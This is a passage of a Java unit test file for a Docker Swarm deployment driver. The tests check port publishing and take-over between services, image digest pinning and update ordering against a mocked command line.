    // The long form with the port's own mode: docker 29 answers 0 to the short `47812:47812/udp`
    // and removes nothing from a host-mode port (proved by hand, 2026-12-07).
    assertEquals(
        List.of("mode=host,published=47812,target=47812,protocol=udp"),
        after(update, "--publish-rm"),
        update.toString());
  }

  @Test
  void anUpdateWithNoPortsLiveOrDeclaredTouchesNoPorts() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));

    driver.apply(spec());

    assertEquals(1, cli.count(SwarmDeploymentDriver.SPEC_PORTS_FORMAT), "one read per update");
    assertTrue(cli.matching("service update").stream().noneMatch(t -> t.startsWith("--publish")));
  }

  // --- stop-first by digest (qits-3259 T1.2) ------------------------------------------------------

  @Test
  void theLocalDigestOfTheImagesOwnRepositoryPinsIt() {
    String digest = "sha256:" + "b".repeat(64);
    assertEquals(
        java.util.Optional.of(IMAGE + "@" + digest),
        SwarmDeploymentDriver.pinnedTo(
            IMAGE,
            List.of(
                "mirror.example/qits/qits-gateway@sha256:" + "c".repeat(64),
                "qits-platform-artifacts:8080/qits/qits-gateway@" + digest)));
    assertEquals(java.util.Optional.empty(), SwarmDeploymentDriver.pinnedTo(IMAGE, List.of()));
  }

  @Test
  void theDigestIsReadFromTheLocalStoreWithoutAPull() {
    SwarmDeploymentDriver driver = driver();
    String digest = "sha256:" + "d".repeat(64);
    cli.script("image inspect", result(0, "qits-platform-artifacts:8080/qits/qits-gateway@" + digest + "\n"));

    assertEquals(java.util.Optional.of(IMAGE + "@" + digest), driver.localDigest(IMAGE));
    assertEquals(0, cli.count("pull"), "no registry call");
  }

  // --- takes_over_publishes_from (qits-3259 T1.3) -------------------------------------------------

  private DeploymentDriver.ServiceSpec taker() {
    DeploymentDriver.ServiceSpec base = spec();
    return base.withShape(
            new DeclaredShape(List.of(), List.of("47812:47812/udp"), List.of(), List.of(), List.of(), 1, null))
        .withAccess(AccessShape.NONE.withTakesOverPublishesFrom("qits-edge-private"));
  }

  @Test
  void aTakeOverFreesThePortBeforeTheTakerIsCreatedWithIt() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} dev-qits-edge-private", result(0, "edge123"));
    cli.script(
        SwarmDeploymentDriver.SPEC_PORTS_FORMAT + " dev-qits-edge-private",
        result(0, "47812:47812/udp host\n"),
        result(0, ""));
    cli.script("service.name=dev-qits-edge-private", result(0, "c1\n"), result(0, ""));

    DeploymentDriver.ApplyResult applied = driver.apply(taker());

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    List<String> joined = cli.calls.stream().map(argv -> String.join(" ", argv)).toList();
    int yielded =
        indexOf(
            joined,
            "service update --detach --publish-rm mode=host,published=47812,target=47812,protocol=udp"
                + " --update-order");
    int created = indexOf(joined, "service create");
    assertTrue(yielded >= 0, joined.toString());
    assertTrue(
        joined.get(yielded).endsWith(
            "--update-order start-first --stop-grace-period 2s dev-qits-edge-private"),
        joined.get(yielded));
    assertTrue(created > yielded, "the taker is created after the edge let go: " + joined);
    assertEquals(2, cli.count("service.name=dev-qits-edge-private"), "waited for the old task");
    assertTrue(cli.matching("service create").contains("published=47812,target=47812,protocol=udp,mode=host")
        || String.join(" ", cli.matching("service create")).contains("47812"),
        cli.matching("service create").toString());
  }

  @Test
  void aTakeOverWithNoHolderIsAPlainCreate() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} dev-qits-edge-private", result(1, "no such service"));

    driver.apply(taker());

    assertEquals(0, cli.count("--publish-rm"), "a cold boot: nobody to take from");
    assertEquals(1, cli.count("service create"));
  }

  @Test
  void anExistingTakerGetsThePortByPublishAdd() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "gw123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} dev-qits-edge-private", result(1, "no such service"));

    driver.apply(taker());

    List<String> update = cli.matching("service update");
    assertEquals(
        List.of("published=47812,target=47812,protocol=udp,mode=host"),
        after(update, "--publish-add"),
        update.toString());
  }

  private static int indexOf(List<String> calls, String contains) {
    for (int i = 0; i < calls.size(); i++) {
      if (calls.get(i).contains(contains)) {
        return i;
      }
    }
    return -1;
  }

  @Test
  void aPortAnotherApplicationTookOverIsLeftOutOfDeploymentConfigsPublishes() {
    // qits-3259 review: extras publishes are filtered like declared ones.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.publishes[0]", "8081:8080",
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.publishes[1]", "47812:47812/udp"));
    DeploymentDriver.ServiceSpec yielding =
        spec().withAccess(AccessShape.NONE.withYieldedPorts(java.util.Set.of("47812/udp")));

    List<String> argv = driver.buildCreateArgv(yielding, "dev-qits-gateway", List.of("qits-net"));

    assertTrue(argv.containsAll(List.of("--publish", "published=8081,target=8080,mode=host")));
    assertFalse(String.join(" ", argv).contains("47812"), argv.toString());
  }

  @Test
  void aYieldingServiceThatKeepsAHostPortKeepsItsOwnUpdateOrder() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} dev-qits-edge-private", result(0, "edge123"));
    cli.script(
        SwarmDeploymentDriver.SPEC_PORTS_FORMAT + " dev-qits-edge-private",
        result(0, "47812:47812/udp host\n8443:8443/tcp host\n"),
        result(0, "8443:8443/tcp host\n"));
    cli.script(
        SwarmDeploymentDriver.SPEC_PORT_MODES_FORMAT + " dev-qits-edge-private",
        result(0, "47812/udp host\n8443/tcp host\n"));
    cli.script(
        SwarmDeploymentDriver.UPDATE_ORDER_FORMAT + " dev-qits-edge-private",
        result(0, "stop-first\n"));
    cli.script("service.name=dev-qits-edge-private", result(0, "c1\n"), result(0, ""));

    driver.apply(taker());

    String yielded = String.join(" ", cli.matching("--publish-rm"));
    assertTrue(
        yielded.endsWith("--update-order stop-first --stop-grace-period 2s dev-qits-edge-private"),
        yielded);
  }
}
